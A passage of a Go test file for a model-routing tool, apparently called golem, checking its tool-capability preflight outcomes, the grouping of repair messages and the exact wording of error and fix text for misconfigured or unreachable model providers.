	if got := entryTextOf(outcomeEntry([]chainOutcome{noTool}, callerSwitchRefused, newRepairFacts(cfg(nil), origin, true, repairRun{readsSaved: true}, noEndpoints))); got.fix != decl+pointer {
		t.Errorf("undeclared fix = %q", got.fix)
	}
	if got := entryTextOf(outcomeEntry([]chainOutcome{noTool}, callerSwitchRefused, newRepairFacts(cfg([]string{"chat", "stream"}), origin, true, repairRun{readsSaved: true}, noEndpoints))); got.fix != decl {
		t.Errorf("declared fix = %q; want no pointer", got.fix)
	}
}

// TestRecommendationRefusalCauses pins that a refused candidate and a registry
// outage keep their own causes in recommendation mode.
func TestRecommendationRefusalCauses(t *testing.T) {
	var calls []string
	cand := provider.ModelKey{Provider: "p", Model: "c"}
	reg := ocReg{calls: &calls, rec: []provider.ModelKey{cand}}
	res := &fakeToolResolver{errs: map[provider.ModelKey]error{cand: wrapped(provider.ErrAutomaticProbeBudgetExhausted)}}
	_, outs, err := preflightToolCapable(t.Context(), reg, chainRoute{label: "agent"}, noEndpoints, res)
	if err == nil || len(outs) != 1 || outs[0].cause != outcomeNotChecked || outs[0].key != cand || outs[0].chain != chainRecommend {
		t.Errorf("spent allowance: %+v, %v", outs, err)
	}
	reg.recErr = errors.New("registry down")
	_, outs, err = preflightToolCapable(t.Context(), reg, chainRoute{label: "agent"}, noEndpoints, res)
	if err == nil || len(outs) != 1 || outs[0].cause != outcomeLookupFailed || outs[0].position != -1 {
		t.Errorf("registry outage: %+v, %v", outs, err)
	}
}

// TestBareSelectorOutcomes pins one outcome per provider decided, in order.
func TestBareSelectorOutcomes(t *testing.T) {
	bp, bq := provider.ModelKey{Provider: "p", Model: "bare"}, provider.ModelKey{Provider: "q", Model: "bare"}
	var calls []string
	reg := ocReg{calls: &calls, any: map[string][]provider.ModelKey{"bare": {bp, bq}}}
	res := res857{calls: &calls, states: map[provider.ModelKey]fingerprint.CapProbeState{bp: fingerprint.CapProbeNo, bq: fingerprint.CapProbeInconclusive}}
	_, outs, _ := preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"bare"}, label: "agent"}, noEndpoints, res)
	if len(outs) != 2 || outs[0].key != bp || outs[0].cause != outcomeNoToolCall || outs[1].key != bq || outs[1].cause != outcomeInconclusive {
		t.Fatalf("outcomes = %+v", outs)
	}
	if got := entryTextOf(outcomeEntry(outs[:1], callerFatal, copyFacts(t, true, false, false))).headline; got != "p/bare is recorded as not calling tools" {
		t.Errorf("headline = %q; want the qualified selector", got)
	}

	reg.anyErr = map[string]error{"bare": errors.New("aggregate")}
	_, outs, _ = preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"bare"}, label: "agent"}, noEndpoints, res)
	if len(outs) != 1 || outs[0].key.Provider != "" || outs[0].cause != outcomeLookupFailed || outs[0].lookup.kind != lookupOther {
		t.Errorf("aggregate error outcomes = %+v", outs)
	}
	reg.anyErr = map[string]error{"bare": fmt.Errorf("all providers failed: %w", notFound857{bp})}
	_, outs, _ = preflightToolCapable(t.Context(), reg, chainRoute{chain: []string{"bare"}, label: "agent"}, noEndpoints, res)
	if len(outs) != 1 || outs[0].key.Provider != "" || outs[0].cause != outcomeNotListed {
		t.Errorf("not found outcomes = %+v", outs)
	}
}

// TestDispatchLabelKept pins the dispatch label in warnings and the dispatch
// chain in outcomes.
func TestDispatchLabelKept(t *testing.T) {
	var calls []string
	warns, outs, err := preflightToolCapable(t.Context(), ocReg{calls: &calls},
		chainRoute{chain: []string{"p/m"}, label: dispatchPreflightLabel, kind: chainDispatch}, noEndpoints, nil)
	want := `dispatch fallback "p/m" is not tool-capable (chat|stream|tool_call); if it supports function calling, add "capabilities": ["chat","generate","stream","tool_call"] to the model entry for "p/m" in models.json`
	if err == nil || len(warns) != 1 || warns[0] != want {
		t.Errorf("warnings = %q, %v", warns, err)
	}
	if len(outs) != 1 || outs[0].chain != chainDispatch {
		t.Errorf("outcomes = %+v", outs)
	}
}

// TestPreflightOutcomeErrorKeepsBytes pins that the outcome carrier changes
// neither the text nor the classification of a preflight error.
func TestPreflightOutcomeErrorKeepsBytes(t *testing.T) {
	var calls []string
	for _, tt := range []struct {
		name       string
		reg        ocReg
		route      chainRoute
		want       string
		capability bool
	}{
		{"deterministic gap", ocReg{calls: &calls}, chainRoute{chain: []string{"p/m"}, label: "agent"},
			"golem: tool-capability preflight failed:\n" + `agent fallback "p/m" is not tool-capable (chat|stream|tool_call); if it supports function calling, add "capabilities": ["chat","generate","stream","tool_call"] to the model entry for "p/m" in models.json`, true},
		{"provider failure", ocReg{calls: &calls, errs: map[provider.ModelKey]error{keyPM: connStatusErr{code: 503}}}, chainRoute{chain: []string{"p/m"}, label: "agent"},
			"golem: tool-capability preflight failed:\n" + `agent fallback "p/m": cannot reach provider "p" at "http://127.0.0.1:1" (GET /v1/models -> 503 Service Unavailable); check server/base_url`, false},
		{"empty recommendation", ocReg{calls: &calls}, chainRoute{label: "agent"},
			"golem: no tool-capable model available (require chat|stream|tool_call)", true},
		{"recommendation outage", ocReg{calls: &calls, recErr: errors.New("down")}, chainRoute{label: "agent"},
			"golem: tool-capability preflight (recommend): down", false},
	} {
		t.Run(tt.name, func(t *testing.T) {
			_, outs, err := preflightToolCapable(t.Context(), tt.reg, tt.route, endpoint, nil)
			if err == nil || err.Error() != tt.want {
				t.Fatalf("err = %v\nwant %q", err, tt.want)
			}
			if isPreflightCapabilityError(err) != tt.capability {
				t.Errorf("isPreflightCapabilityError = %v", !tt.capability)
			}
			folded := fmt.Errorf("%s\n%w", "backend warning", err)
			po, ok := preflightOutcomesOf(folded)
			if !ok || po.Error() != tt.want || !reflect.DeepEqual(po.outcomes, outs) || errors.Unwrap(err) != po.err {
				t.Errorf("preflightOutcomesOf = %+v, %v", po, ok)
			}
		})
	}
}

// TestRecommendNoCandidateOutcome pins the recommendation-level outcome.
func TestRecommendNoCandidateOutcome(t *testing.T) {
	var calls []string
	cand := provider.ModelKey{Provider: "p", Model: "c"}
	for name, res := range map[string]toolCallResolver{
		"no resolver": nil,
		"answered no": &fakeToolResolver{states: map[provider.ModelKey]fingerprint.CapProbeState{cand: fingerprint.CapProbeNo}},
	} {
		t.Run(name, func(t *testing.T) {
			reg := ocReg{calls: &calls}
			if res != nil {
				reg.rec = []provider.ModelKey{cand}
			}
			_, outs, err := preflightToolCapable(t.Context(), reg, chainRoute{label: "agent"}, noEndpoints, res)
			want := []chainOutcome{{chain: chainRecommend, position: -1, cause: outcomeNoCandidate}}
			if res != nil {
				want[0].cause, want[0].key = outcomeNoToolCall, cand
			}
			if err == nil || !reflect.DeepEqual(outs, want) {
				t.Errorf("outcomes = %+v, %v; want %+v", outs, err, want)
			}
			oe, ok := preflightOutcomesOf(err)
			if !ok || len(oe.outcomes) != 1 || oe.outcomes[0].cause != outcomeNoCandidate {
				t.Errorf("failed recommendation lost the no-candidate repair: %+v", oe)
			}
		})
	}
}

func TestRecommendationNamesInconclusiveCandidate(t *testing.T) {
	first := provider.ModelKey{Provider: "p", Model: "first"}
	second := provider.ModelKey{Provider: "p", Model: "second"}
	var calls []string
	reg := ocReg{calls: &calls, rec: []provider.ModelKey{first, second}}
	resolver := &fakeToolResolver{states: map[provider.ModelKey]fingerprint.CapProbeState{
		first: fingerprint.CapProbeInconclusive, second: fingerprint.CapProbeInconclusive,
	}}
	_, outcomes, err := preflightToolCapable(t.Context(), reg, chainRoute{label: "agent"}, endpoint, resolver)
	const machineError = "golem: no tool-capable model available (require chat|stream|tool_call)"
	if err == nil || err.Error() != machineError {
		t.Fatalf("machine error = %v, want %q", err, machineError)
	}
	if len(outcomes) != 2 || outcomes[0].key != first || outcomes[1].key != second ||
		outcomes[0].cause != outcomeInconclusive || outcomes[1].cause != outcomeInconclusive {
		t.Fatalf("recommendation outcomes = %+v", outcomes)
	}
	got := fatalLine(err, copyFacts(t, true, false, false), consoleStyle{})
	if strings.Count(got, "p's recommended model is not confirmed") != 1 || strings.Contains(got, "p/") {
		t.Errorf("fatal diagnostic repeats a shared problem or names a listed model:\n%s", got)
	}
	for _, want := range []string{"no recommended model could be confirmed", "p's recommended model is not confirmed to call tools", "The tool-call check was inconclusive."} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in fatal diagnostic:\n%s", want, got)
		}
	}
}

// Inconclusive candidates on one provider whose stored reason or cooldown
// differ are separate problems; identical ones still collapse into the first.
// Only the human diagnostic changes: the machine error is the same (#857 X8,
// Y1: the exact expiry, since entries drawn at one instant can differ even
// when the expiries share a minute).
func TestRecommendationKeepsDistinctInconclusiveEvidence(t *testing.T) {
	// diagnose fails a recommendation whose candidates on p hold checks, and
	// returns main's -v fatal text drawn with rf.
	diagnose := func(t *testing.T, models []string, checks []provider.ToolCallEvidence, rf repairFacts) string {
		t.Helper()
		var keys []provider.ModelKey
		states := map[provider.ModelKey]fingerprint.CapProbeState{}
		evidence := map[provider.ModelKey]provider.ToolCallEvidence{}
		for i, m := range models {
			k := provider.ModelKey{Provider: "p", Model: m}
			keys = append(keys, k)
			states[k] = fingerprint.CapProbeInconclusive
			evidence[k] = checks[i]
		}
		var calls []string
		resolver := evidenceResolver{fakeToolResolver: &fakeToolResolver{states: states}, checks: evidence}
		_, _, err := preflightToolCapable(t.Context(), ocReg{calls: &calls, rec: keys}, chainRoute{label: "agent"}, endpoint, resolver)
		const machineError = "golem: no tool-capable model available (require chat|stream|tool_call)"
		if err == nil || err.Error() != machineError {
			t.Fatalf("machine error = %v, want %q", err, machineError)
		}
		return fatalText(err, rf, consoleStyle{}, true, false)
	}
	t.Run("reasons and expiries", func(t *testing.T) {
		soon := time.Now().Truncate(time.Minute).Add(time.Hour)
		cutOff := provider.ToolCallEvidence{Detail: fingerprint.DetailCutOff, ExpiresAt: soon, Known: true}
		got := diagnose(t, []string{"first", "second", "third", "fourth", "fifth"}, []provider.ToolCallEvidence{
			cutOff,
			{Detail: fingerprint.DetailRequestRejected, ExpiresAt: soon, Known: true},
			cutOff, // identical to first: collapses into it
			{Detail: fingerprint.DetailCutOff, ExpiresAt: soon.Add(time.Hour), Known: true},
			{Detail: fingerprint.DetailCutOff, ExpiresAt: soon.Add(10 * time.Second), Known: true}, // the minute first shows, another expiry
		}, copyFacts(t, true, false, false))
		// first, second, fourth and fifth: each names the provider, never the
		// listed model (#917).
		for _, want := range []string{"the reply hit its length limit", "the server rejected both test requests"} {
			if !strings.Contains(got, want) {
				t.Errorf("missing %q in fatal diagnostic:\n%s", want, got)
			}
		}
		if n := strings.Count(got, "p's recommended model is not confirmed to call tools"); n != 4 || strings.Contains(got, "p/") {
			t.Errorf("fatal diagnostic has %d problems, want 4 (an identical one collapses), or names a listed model:\n%s", n, got)
		}
	})
	t.Run("one minute, drawn between the expiries", func(t *testing.T) {
		rf := copyFacts(t, true, false, false)
		rf.now = time.Date(2026, 12, 6, 10, 30, 20, 0, time.Local)
		at := func(sec int) time.Time { return time.Date(2026, 12, 6, 10, 30, sec, 0, time.Local) }
		got := diagnose(t, []string{"early", "late"}, []provider.ToolCallEvidence{
			{Detail: fingerprint.DetailCutOff, ExpiresAt: at(5), Known: true},  // expired when drawn
			{Detail: fingerprint.DetailCutOff, ExpiresAt: at(55), Known: true}, // still holds
		}, rf)
		if strings.Count(got, "p's recommended model is not confirmed") != 2 || !strings.Contains(got, "Its cooldown expires at 10:30.") {
			t.Errorf("the cooldown that still holds is not shown:\n%s", got)
		}
	})
}

// Details retain each candidate. Problems name the first per cause and provider.
func TestRecommendOutcomesCapped(t *testing.T) {
	const (
		refusedErr = "golem: no recommended model could be confirmed tool-capable: the automatic capability checks for this run are used up; the next golem run has a fresh allowance, and golem models -probe-all checks the configured agent chain"
		noneErr    = "golem: no tool-capable model available (require chat|stream|tool_call)"
	)
	cands := func(prov string, n int) []provider.ModelKey {
		var keys []provider.ModelKey
		for i := range n {
			keys = append(keys, provider.ModelKey{Provider: prov, Model: fmt.Sprintf("c%d", i)})
		}
		return keys
	}
	rec := func(prov, model string, c outcomeCause, l lookupDetail) chainOutcome {
		return chainOutcome{chain: chainRecommend, key: provider.ModelKey{Provider: prov, Model: model}, position: -1, cause: c, lookup: l}
	}
	spent := wrapped(provider.ErrAutomaticProbeBudgetExhausted)
	check401 := lookupDetail{kind: lookupHTTP, operation: "tool check", status: 401, endpoint: "http://127.0.0.1:1"}
	for _, tt := range []struct {
		name    string
		keys    []provider.ModelKey
		err     error
		want    []chainOutcome
		wantErr string
	}{
		{"three refused on one provider", cands("p", 3), spent, []chainOutcome{rec("p", "c0", outcomeNotChecked, lookupDetail{})}, refusedErr},
		{"refused on two providers", append(cands("p", 3), cands("q", 2)...), spent,
			[]chainOutcome{rec("p", "c0", outcomeNotChecked, lookupDetail{}), rec("q", "c0", outcomeNotChecked, lookupDetail{})}, refusedErr},
		{"401 on every candidate", cands("p", 3), wrapped(connStatusErr{code: 401}), []chainOutcome{rec("p", "c0", outcomeCheckFailed, check401)}, noneErr},
		{"another check error", cands("p", 1), errors.New("boom"),
			[]chainOutcome{rec("p", "c0", outcomeCheckFailed, lookupDetail{kind: lookupOther, operation: "tool check", endpoint: "http://127.0.0.1:1"})}, noneErr},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var calls []string
			errs := map[provider.ModelKey]error{}
			for _, k := range tt.keys {
				errs[k] = tt.err
			}
			_, outs, err := preflightToolCapable(t.Context(), ocReg{calls: &calls, rec: tt.keys}, chainRoute{label: "agent"}, endpoint, &fakeToolResolver{errs: errs})
			if err == nil || err.Error() != tt.wantErr {
				t.Fatalf("err = %v\nwant %q", err, tt.wantErr)
			}
			if len(outs) != len(tt.keys) {
				t.Errorf("got %d outcomes for %d candidates", len(outs), len(tt.keys))
			}
			oe, ok := preflightOutcomesOf(err)
			if !ok || !reflect.DeepEqual(oe.outcomes, tt.want) {
				t.Errorf("problem outcomes = %+v, want %+v", oe, tt.want)
			}
		})
	}

	// A 401 on every candidate is one key repair, never "no model calls tools".
	keys := cands("p", 3)
	errs := map[provider.ModelKey]error{}
	for _, k := range keys {
		errs[k] = wrapped(connStatusErr{code: 401})
	}
	var calls []string
	_, outs, _ := preflightToolCapable(t.Context(), ocReg{calls: &calls, rec: keys}, chainRoute{label: "agent"}, endpoint, &fakeToolResolver{errs: errs})
	rf := copyFacts(t, true, false, false)
	if got := entryTextOf(outcomeEntry(outs, callerFatal, rf)); got.headline != "p refused the tool check for p's recommended model (HTTP 401)" || got.fix != "check its api key in ~/proj/models.json" {
		t.Errorf("401 entry = %+v", got)
	}

	// Fifty refused candidates render as a few lines, not one entry each.
	keys = cands("p", 50)
	errs = map[provider.ModelKey]error{}
	for _, k := range keys {
		errs[k] = spent
	}
	_, _, err := preflightToolCapable(t.Context(), ocReg{calls: &calls, rec: keys}, chainRoute{label: "agent"}, endpoint, &fakeToolResolver{errs: errs})
	oe, ok := preflightOutcomesOf(err)
	if !ok || err.Error() != refusedErr {
		t.Fatalf("err = %v", err)
	}
	if out := renderFatalPreflight(oe, rf, consoleStyle{false, 80}, false, false); strings.Count(out, "\n") >= 15 {
		t.Errorf("fifty refused candidates render %d lines:\n%s", strings.Count(out, "\n"), out)
	}
}

func TestRecommendProblemsGroupByRepair(t *testing.T) {
	keys := []provider.ModelKey{{Provider: "p", Model: "one"}, {Provider: "p", Model: "two"}, {Provider: "p", Model: "three"}}
	for _, tc := range []struct {
		name           string
		lastStatus     int
		wantRateLimits int
	}{
		{"same status", 401, 0},
		{"different status", 429, 1},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var calls []string
			resolver := &fakeToolResolver{errs: map[provider.ModelKey]error{
				keys[0]: connStatusErr{code: 401}, keys[1]: connStatusErr{code: 401}, keys[2]: connStatusErr{code: tc.lastStatus},
			}}
			_, _, err := preflightToolCapable(t.Context(), ocReg{calls: &calls, rec: keys}, chainRoute{label: "agent"}, endpoint, resolver)
			got := flat(fatalLine(err, copyFacts(t, true, false, false), consoleStyle{}))
			if strings.Count(got, "HTTP 401") != 1 || strings.Count(got, "check its api key") != 1 ||
				strings.Count(got, "HTTP 429") != tc.wantRateLimits || strings.Count(got, "rate limit to reset") != tc.wantRateLimits {
				t.Errorf("fatal repairs: %s", got)
			}
		})
	}
}

// copyFactsConfig is a loaded config under a fresh home: providers p, oc
// (key from $OC_KEY), lit (a literal key) and ollama; agent chain p/m -> p/f;
// p/f and p/d declared.
func copyFactsConfig(t *testing.T) *config.Config {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	t.Setenv("OC_KEY", "synthetic-857")
	path := filepath.Join(t.TempDir(), "models.json")
	if err := os.WriteFile(path, []byte(`{
  "providers": {
    "p": {"base_url": "http://127.0.0.1:1", "api_format": "openai-compat"},
    "oc": {"base_url": "https://oc.example/v1", "api_format": "openai-compat", "api_key": "${OC_KEY}"},
    "lit": {"base_url": "https://lit.example/v1", "api_format": "openai-compat", "api_key": "sk-synthetic-857"},
    "ollama": {"base_url": "http://127.0.0.1:11434", "api_format": "ollama"}
  },
  "models": {
    "main": {"name": "m", "provider": "p", "type": "dense", "fallbacks": ["fb"]},
    "fb": {"name": "f", "provider": "p", "type": "dense", "capabilities": ["chat", "stream"]},
    "decl": {"name": "d", "provider": "p", "type": "dense", "capabilities": ["chat", "stream"]}
  },
  "defaults": {"agent": "main"}
}`), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, err := config.Load(path)
	if err != nil {
		t.Fatal(err)
	}
	return cfg
}

// copyFacts is the repair facts for copyFactsConfig, loaded from
// ~/proj/models.json (or, not loaded, the configless path), in a run that
// reads saved answers.
func copyFacts(t *testing.T, loaded, planning, ollamaOverride bool) repairFacts {
	t.Helper()
	cfg := copyFactsConfig(t)
	home, _ := os.UserHomeDir()
	return newRepairFacts(cfg, config.Origin{Path: filepath.Join(home, "proj", "models.json")}, loaded,
		repairRun{planning: planning, ollamaOverride: ollamaOverride, readsSaved: true}, endpoint)
}

// configlessFacts is the repair facts of a run with no models.json: the one
// default ollama provider, at ollamaURL when -ollama-url passed it.
func configlessFacts(t *testing.T, ollamaURL string) repairFacts {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	url := ollamaURL
	if url == "" {
		url = "http://127.0.0.1:11434"
	}
	eff := &config.Config{Providers: map[string]config.ProviderConfig{"ollama": {BaseURL: url, APIFormat: "ollama"}}}
	return newRepairFacts(eff, config.Origin{}, false, repairRun{ollamaOverride: ollamaURL != "", readsSaved: true}, newPreflightEndpointResolver(eff, ollamaURL, "", ""))
}

// TestConfiglessRepairs pins that a run with no models.json is never told to
// edit one: it names the endpoint and -ollama-url, or the file to create.
func TestConfiglessRepairs(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("the configless path is per-OS")
	}
	create := "~/.config/go-llm/models.json"
	if runtime.GOOS == "darwin" {
		create = "~/Library/Application Support/go-llm/models.json"
	}
	key := provider.ModelKey{Provider: "ollama", Model: "m"}
	at := func(c outcomeCause, l lookupDetail) []chainOutcome {
		return []chainOutcome{{chain: chainAgent, selector: key.String(), key: key, chainLen: 1, cause: c, lookup: l}}
	}
	down := lookupDetail{kind: lookupTransport, operation: "model list (GET /api/tags)", endpoint: "http://127.0.0.1:11434"}
	failedAt := func(k provider.ModelKey, kind lookupKind, ep string) []chainOutcome {
		return []chainOutcome{{chain: chainAgent, selector: k.String(), key: k, chainLen: 1, cause: outcomeLookupFailed,
			lookup: lookupDetail{kind: kind, operation: "model list (GET /v1/models)", endpoint: ep}}}
	}
	// loaded rows run on copyFacts with -ollama-url passed: a loaded config
	// whose oc provider was set by -base-url.
	oc := provider.ModelKey{Provider: "oc", Model: "m"}
	for _, tt := range []struct {
		name, ollamaURL string
		loaded          bool
		group           []chainOutcome
		want            string
	}{
		{name: "refused, default URL", group: failedAt(key, lookupRefused, "http://127.0.0.1:11434"),
			want: "check that ollama is running at http://127.0.0.1:11434, or pass -ollama-url"},
		{name: "refused, -ollama-url", ollamaURL: "http://127.0.0.1:9", group: failedAt(key, lookupRefused, "http://127.0.0.1:9"),
			want: "check that ollama is running at http://127.0.0.1:9, or fix -ollama-url"},
		{name: "refused, loaded with -ollama-url", loaded: true, group: failedAt(key, lookupRefused, "http://127.0.0.1:11434"),
			want: "check that ollama is running at http://127.0.0.1:11434, or fix -ollama-url"},
		{name: "certificate, -ollama-url", ollamaURL: "https://127.0.0.1:9", group: failedAt(key, lookupCertificate, "https://127.0.0.1:9"),
			want: "check ollama's certificate or the URL scheme in -ollama-url"},
		{name: "certificate, default URL", group: failedAt(key, lookupCertificate, "http://127.0.0.1:11434"),
			want: "check ollama's certificate, or pass -ollama-url"},
		{name: "certificate, loaded with -base-url", loaded: true, group: failedAt(oc, lookupCertificate, "https://oc.example/v1"),
			want: "check oc's certificate or the URL scheme in -base-url"},
		{name: "host not found, default URL", group: failedAt(key, lookupHostNotFound, "http://127.0.0.1:11434"),
			want: "check ollama's host name, or pass -ollama-url"},
		{name: "recommendation could not list, -ollama-url", ollamaURL: "http://127.0.0.1:9", group: []chainOutcome{{chain: chainRecommend, position: -1, cause: outcomeLookupFailed}},
			want: "check that ollama is running at http://127.0.0.1:9, or fix -ollama-url"},
		{name: "recommendation could not list, default URL", group: []chainOutcome{{chain: chainRecommend, position: -1, cause: outcomeLookupFailed}},
			want: "check that ollama is running at http://127.0.0.1:11434, or pass -ollama-url"},
		{name: "server down", group: at(outcomeLookupFailed, down), want: "check that ollama is running at http://127.0.0.1:11434, or pass -ollama-url"},
		{name: "no model confirmed", group: []chainOutcome{{chain: chainRecommend, position: -1, cause: outcomeNoCandidate}},
			want: "create " + create + " with a role whose model calls tools and set defaults.agent to it"},
		{name: "undeclared", group: at(outcomeNotDeclared, lookupDetail{}),
			want: `if you know it calls tools, create ` + create + ` declaring "chat", "stream" and "tool_call" for ollama/m, then restart golem (see docs/golem.md, Capability checks)`},
		{name: "key refused", group: at(outcomeLookupFailed, lookupDetail{kind: lookupHTTP, operation: "model list (GET /api/tags)", status: 401}),
			want: "create " + create + " with ollama's api_key"},
		{name: "unbound", group: at(outcomeUnbound, lookupDetail{}), want: "pass -ollama-url"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			facts := configlessFacts(t, tt.ollamaURL)
			if tt.loaded {
				facts = copyFacts(t, true, false, true)
			}
			got := entryTextOf(outcomeEntry(tt.group, callerFatal, facts)).fix
			if got != tt.want {
				t.Errorf("fix =\n%q\nwant\n%q", got, tt.want)
			}
			if strings.Contains(got, " in "+create) {
				t.Errorf("a configless run is told to edit %s: %q", create, got)
			}
		})
	}
}

// entryText is an attention entry flattened to its text.
type entryText struct{ headline, reason, consequence, fix, detail string }

func entryTextOf(e attentionEntry) entryText {
	return entryText{partsText(e.headline), partsText(e.reason), e.consequence, partsText(e.fix), e.detail}
}

// TestGroupOutcomes pins section 10's grouping.
func TestGroupOutcomes(t *testing.T) {
	rf := copyFacts(t, true, false, false)
	nl := func(sel string, pos int, roles ...string) chainOutcome {
		k, _ := parseSelector(sel)
		return chainOutcome{chain: chainAgent, selector: sel, key: k, position: pos, chainLen: 3, roles: roles, cause: outcomeNotListed}
	}
	direct := nl("p/x", 0)
	direct.chainLen = 1
	lookup404 := nl("p/y", 1, "y")
	lookup404.cause, lookup404.lookup = outcomeLookupFailed, lookupDetail{kind: lookupHTTP, status: 404}
	passed, deferred := nl("p/ok", 0, "ok"), nl("p/later", 2, "later")
	passed.cause, deferred.cause = outcomePassed, outcomeDeferred
	shared := nl("p/s", 1, "a", "b")
	bare := func(sel string, pos int) chainOutcome {
		return chainOutcome{chain: chainAgent, selector: sel, key: provider.ModelKey{Model: sel}, position: pos, chainLen: 3, cause: outcomeNotListed}
	}
	for _, tt := range []struct {
		name         string
		outs         []chainOutcome
		keepDeferred bool
		want         [][]chainOutcome
	}{
		{"two roles sharing one selector", []chainOutcome{shared}, false, [][]chainOutcome{{shared}}},
		{"two missing fallbacks", []chainOutcome{nl("p/f", 1, "f"), nl("p/g", 2, "g")}, false, [][]chainOutcome{{nl("p/f", 1, "f"), nl("p/g", 2, "g")}}},
		{"primary and fallback", []chainOutcome{nl("p/m", 0, "m"), nl("p/f", 1, "f")}, false, [][]chainOutcome{{nl("p/m", 0, "m")}, {nl("p/f", 1, "f")}}},
		{"direct selector", []chainOutcome{direct, nl("p/m", 0, "m")}, false, [][]chainOutcome{{direct}, {nl("p/m", 0, "m")}}},
		{"listing 404", []chainOutcome{nl("p/f", 1, "f"), lookup404}, false, [][]chainOutcome{{nl("p/f", 1, "f")}, {lookup404}}},
		{"two providers", []chainOutcome{nl("p/f", 1, "f"), nl("q/g", 2, "g")}, false, [][]chainOutcome{{nl("p/f", 1, "f")}, {nl("q/g", 2, "g")}}},
		{"passed and deferred dropped", []chainOutcome{passed, deferred}, false, nil},
		{"deferred kept", []chainOutcome{passed, deferred}, true, [][]chainOutcome{{deferred}}},
		{"providerless outcomes stay apart", []chainOutcome{bare("x", 0), bare("y", 1)}, false, [][]chainOutcome{{bare("x", 0)}, {bare("y", 1)}}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if got := groupOutcomes(tt.outs, rf, tt.keepDeferred); !reflect.DeepEqual(got, tt.want) {
				t.Errorf("groups =\n%+v\nwant\n%+v", got, tt.want)
			}
		})
	}
	// The shared selector's one member names both roles.
	if got := entryTextOf(outcomeEntry([]chainOutcome{shared}, callerFatal, rf)).fix; got != "in ~/proj/models.json, set a and b to model names p lists, or remove them from the fallback lists" {
		t.Errorf("shared fix = %q", got)
	}
}

// TestOutcomeEntryCopy pins the copy table, one row per cause and caller.
func TestOutcomeEntryCopy(t *testing.T) {
	const (
		cp       = "~/proj/models.json"
		declTail = `, declare "chat", "stream" and "tool_call" for `
		decl     = "if you know it calls tools" + declTail
		restart  = " in " + cp + ", then restart golem (see docs/golem.md, Capability checks)"
		pointer  = "; or have golem test it: golem models -probe-all, run with the same config and server flags (see docs/golem.md, Capability checks)"
		fatal    = "Golem does not start."
	)
	at := func(sel string, pos, n int, c outcomeCause) chainOutcome {
		k, _ := parseSelector(sel)
		return chainOutcome{chain: chainAgent, selector: sel, key: k, position: pos, chainLen: n, cause: c}
	}
	roled := func(o chainOutcome, roles ...string) chainOutcome { o.roles = roles; return o }
	failed := func(sel string, kind lookupKind, op string, status int, ep string) chainOutcome {
		o := at(sel, 0, 1, outcomeLookupFailed)
		o.lookup = lookupDetail{kind: kind, operation: op, status: status, endpoint: ep}
		return o
	}
	checkFailed := func(sel string, status int, ep string) chainOutcome {
		o := failed(sel, lookupHTTP, "tool check", status, ep)
		o.cause = outcomeCheckFailed
		return o
	}
	list := "model list (GET /v1/models)"
	rec := func(c outcomeCause) chainOutcome { return chainOutcome{chain: chainRecommend, position: -1, cause: c} }
	type facts struct{ loaded, planning, ollama bool }
	for _, tt := range []struct {
		name   string
		group  []chainOutcome
		caller callerKind
		facts  facts
		want   entryText
	}{
		{"missing primary", []chainOutcome{roled(at("p/m", 0, 2, outcomeNotListed), "main")}, callerFatal, facts{loaded: true},
			entryText{headline: "p doesn't list the primary model m", consequence: fatal, fix: "in " + cp + ", set main to a model name p lists"}},
		{"missing fallback", []chainOutcome{roled(at("p/f", 1, 2, outcomeNotListed), "fb")}, callerFatal, facts{loaded: true},
			entryText{headline: "p doesn't list fallback model f", consequence: fatal, fix: "in " + cp + ", set fb to a model name p lists, or remove it from the fallback lists"}},
		{"missing fallbacks", []chainOutcome{roled(at("p/f", 1, 3, outcomeNotListed), "fb"), roled(at("p/g", 2, 3, outcomeNotListed), "g1", "g2")}, callerFatal, facts{loaded: true},
			entryText{headline: "p doesn't list 2 fallback models: f, g", consequence: fatal, fix: "in " + cp + ", set fb, g1 and g2 to model names p lists, or remove them from the fallback lists"}},
		{"missing direct selector", []chainOutcome{at("p/m", 0, 1, outcomeNotListed)}, callerSwitchRefused, facts{loaded: true},
			entryText{headline: "p doesn't list model m", consequence: "Golem keeps the current model.", fix: "pick a model name p lists"}},
		{"no tool call in the agent chain", []chainOutcome{at("p/m", 2, 3, outcomeNoToolCall)}, callerFatal, facts{loaded: true},
			entryText{headline: "p/m (fallback 2) is recorded as not calling tools", consequence: fatal, fix: decl + "p/m" + restart}}, // a recorded no is fresh: no -probe-all
		{"no tool call outside the agent chain", []chainOutcome{at("p/x", 0, 2, outcomeNoToolCall)}, callerFatal, facts{loaded: true},
			entryText{headline: "p/x (primary) is recorded as not calling tools", consequence: fatal, fix: decl + "p/x" + restart}},
		{"no tool call explicitly declared", []chainOutcome{at("p/f", 1, 2, outcomeNoToolCall)}, callerFatal, facts{loaded: true},
			entryText{headline: "p/f (fallback 1) is recorded as not calling tools", consequence: fatal, fix: decl + "p/f" + restart}},
		{"deferred", []chainOutcome{at("p/f", 1, 2, outcomeDeferred)}, callerSwitchWarned, facts{loaded: true},
			entryText{headline: "p/f (fallback 1) will be checked before golem first routes to it", consequence: "The chain passed its check; /model shows it."}},
		{"inconclusive", []chainOutcome{at("p/m", 0, 1, outcomeInconclusive)}, callerSwitchRefused, facts{loaded: true},
			entryText{headline: "p/m is not confirmed to call tools", reason: "The tool-call check was inconclusive.", consequence: "Golem keeps the current model.", fix: decl + "p/m" + restart + pointer}},
		{"not checked", []chainOutcome{at("p/m", 0, 1, outcomeNotChecked)}, callerSwitchRefused, facts{loaded: true},
			entryText{headline: "p/m was not checked", reason: "This run's automatic checks are used up.", consequence: "It may still work; golem keeps the current model.", fix: decl + "p/m" + restart + pointer}},
		{"not declared", []chainOutcome{at("p/x", 0, 1, outcomeNotDeclared)}, callerRecipeWarned, facts{loaded: true},
